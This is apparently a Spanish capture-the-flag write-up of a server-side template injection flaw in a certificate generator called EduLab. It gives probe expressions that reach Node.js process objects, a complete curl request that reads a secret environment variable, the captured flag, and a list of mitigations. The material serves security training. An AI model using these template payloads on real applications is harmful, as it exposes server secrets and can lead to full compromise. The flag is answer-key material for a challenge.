# TH-013 — SSTI en el generador de certificados

**Categoría:** WEB  
**Vulnerabilidad:** Server-Side Template Injection (SSTI)  
**Aplicación:** EduLab  
**Puerto:** 9015  
**Estado:** Resuelto — bandera confirmada  
**Puntuación indicada por el reto:** 100  
**Solves indicados:** 32

## Objetivo

El generador de certificados permite personalizar una plantilla con marcadores como `{{ nombre }}`, `{{ curso }}` y `{{ fecha }}`. El servidor evalúa las expresiones de la plantilla. El objetivo era aprovechar esa evaluación para acceder al secreto del proceso.

## Análisis

El endpoint de previsualización identificado fue:

`POST /api/certificates/preview`

El cuerpo JSON utiliza la propiedad `template`. Las pruebas confirmaron que las expresiones se evalúan en el servidor:

- `{{ 7 * 7 }}` devolvió `49`.
- `{{ nombre }}` devolvió `ana`.
- `{{ process }}` devolvió la representación del objeto `process`.
- `{{ globalThis }}` devolvió la representación del objeto global.
- `{{ Object.keys(process.env) }}` permitió identificar los nombres de las variables de entorno, entre ellas `SECRET_FLAG`.

Los resultados son consistentes con una evaluación de plantillas en un entorno JavaScript de servidor con acceso a objetos globales de Node.js. No se atribuye el comportamiento a Jinja2.

## Procedimiento reproducible

En la instancia autorizada del laboratorio, con una sesión válida:

1. Confirmar la evaluación aritmética enviando `{{ 7 * 7 }}` en la propiedad `template`.
2. Comprobar el contexto de ejecución con `{{ process }}` y `{{ globalThis }}`.
3. Enumerar únicamente los nombres de las variables de entorno con `{{ Object.keys(process.env) }}`.
4. Consultar la variable de entorno del reto mediante `{{ process.env.SECRET_FLAG }}`.

Ejemplo de petición final:

```bash
curl -sS -b "$COOKIE" \
  -X POST "$BASE/api/certificates/preview" \
  -H "Content-Type: application/json" \
  --data '{"template":"{{ process.env.SECRET_FLAG }}"}'
```

La respuesta observada fue:

```json
{"rendered":"TH{ssti_plantilla_de_certificado_rce}"}
```

## Bandera

`TH{ssti_plantilla_de_certificado_rce}`

## Impacto

La evaluación de plantillas no confiables dentro del contexto del servidor permitió acceder al objeto global de Node.js y leer una variable de entorno secreta. Este comportamiento puede exponer secretos del proceso y, dependiendo de las capacidades disponibles en el motor, comprometer la aplicación.

## Mitigaciones

- No evaluar plantillas proporcionadas por usuarios como código.
- Utilizar un motor de plantillas con sandbox real y acceso explícitamente limitado.
- Deshabilitar el acceso a objetos globales, módulos, proceso y variables de entorno.
- Aplicar una lista permitida de variables de plantilla y escapar correctamente los datos.
- Mantener los secretos fuera del entorno accesible por componentes que procesan contenido no confiable.
- Añadir pruebas de seguridad para expresiones de plantilla y revisión de dependencias.

## Evidencias

Consulta [evidencias/README.md](evidencias/README.md) para el resumen de las respuestas observadas durante la resolución.
